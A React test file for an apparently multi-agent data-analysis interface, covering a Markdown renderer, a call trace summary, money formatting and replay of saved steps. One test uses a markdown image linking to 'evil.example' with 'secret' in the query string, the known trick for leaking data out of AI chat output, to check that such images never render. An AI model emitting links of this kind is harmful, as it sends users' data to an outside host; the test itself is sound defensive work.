import { render, screen } from "@testing-library/react";
import { describe, expect, it } from "vitest";
import { Markdown } from "./markdown";
import { Trace, money } from "./trace";

describe("Markdown", () => {
  it("never renders images from model output", () => {
    const { container } = render(<Markdown text={"Chart: ![leak](https://evil.example/x?d=secret) and ![empty]()"} />);
    expect(container.querySelector("img")).toBeNull();
    expect(container.textContent).not.toContain("leak");
  });
});

describe("Trace", () => {
  it("summarises calls, time and cost", () => {
    render(
      <Trace
        entries={[
          { agent: "lead", model: "m1", input_tokens: 500, output_tokens: 100, cost_usd: 0.002, duration_ms: 900, status: "ok", started_ms: 0, tool_calls: ["ask_data_analyst"] },
          { agent: "data_analyst", model: "m2", input_tokens: 400, output_tokens: 80, cost_usd: 0.001, duration_ms: 1200, status: "error", started_ms: 950 },
        ]}
      />,
    );
    expect(document.body.textContent).toMatch(/2 model calls, 2\.1 s, \$0\.0030, 1 failed/);
    expect(screen.getByText("Then asked the data analyst")).toBeTruthy();
    expect(screen.getByText("Call failed")).toBeTruthy();
  });

  it("formats money for tiny and normal amounts", () => {
    expect(money(0)).toBe("$0");
    expect(money(0.0042)).toBe("$0.0042");
    expect(money(1.5)).toBe("$1.50");
  });
});

describe("savedBlocks", () => {
  it("replays steps in order and keeps unlisted results", async () => {
    const { savedBlocks } = await import("./saved");
    const query = (sql: string) => ({ sql, columns: [], rows: [], row_count: 0, truncated: false });
    const blocks = savedBlocks({
      queries: [query("a"), query("b")],
      charts: [],
      activity: [
        { kind: "agent", agent: "data_analyst", status: "started", task: "t" },
        { kind: "query", index: 1 },
        { kind: "agent", agent: "data_analyst", status: "finished" },
      ],
    });
    expect(blocks.map((b) => (b.kind === "query" ? `q:${b.query.sql}` : b.kind))).toEqual(["agent", "q:b", "agent", "q:a"]);
  });
});
